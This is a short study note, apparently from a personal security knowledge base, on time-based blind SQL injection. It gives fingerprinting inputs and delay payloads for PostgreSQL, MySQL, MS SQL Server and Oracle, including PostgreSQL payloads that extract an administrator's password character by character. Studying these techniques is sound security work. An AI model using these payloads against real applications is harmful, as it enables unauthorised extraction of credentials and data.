---
tags:
  - web
  - sqli
  - blind-sqli
---
# SQLi - Time-Based Blind SQLi

In **time-based blind SQLi**, you infer `true`/`false` conditions by measuring how long the server takes to respond. If your condition is true, the database triggers a delay (e.g., 10 seconds).

## String Concatenation Fingerprinting
- `abc' || 'def` — Works in **Oracle**, **PostgreSQL**, or **SQLite** (returns `200`).
- `abc' + 'def` — Works in **MS SQL Server**.
- `abc' 'def` (space) — Works in **MySQL**.

## Delay Payloads by DBMS

### PostgreSQL (`pg_sleep()`)
```sql
-- Confirm vulnerability
' || pg_sleep(10)--

-- Conditional check
' || (SELECT CASE WHEN (username='administrator') THEN pg_sleep(10) ELSE pg_sleep(0) END FROM users)--

-- Check password length
' || (SELECT CASE WHEN (LENGTH(password)>19) THEN pg_sleep(10) ELSE pg_sleep(0) END FROM users WHERE username='administrator')--

-- Brute-force character by character
' || (SELECT CASE WHEN (username='administrator' AND SUBSTRING(password,1,1)='a') THEN pg_sleep(10) ELSE pg_sleep(0) END FROM users)--
```

### MySQL (`SLEEP()`)
```sql
' AND IF(1=1, SLEEP(10), 1)--
```

### Microsoft SQL Server (`WAITFOR DELAY`)
```sql
'; IF (1=1) WAITFOR DELAY '0:0:10'--
```

### Oracle (`dbms_pipe.receive_message`)
```sql
' AND (SELECT CASE WHEN (1=1) THEN dbms_pipe.receive_message('a',10) ELSE NULL END FROM dual)--
```

## Related
- [[SQLi - Boolean-Based Blind SQLi (Cookie, LENGTH, SUBSTRING)]]
- [[SQLi - Error-Based Blind SQLi]]
- [[SQLi - Out-of-Band (OAST) Blind SQLi]]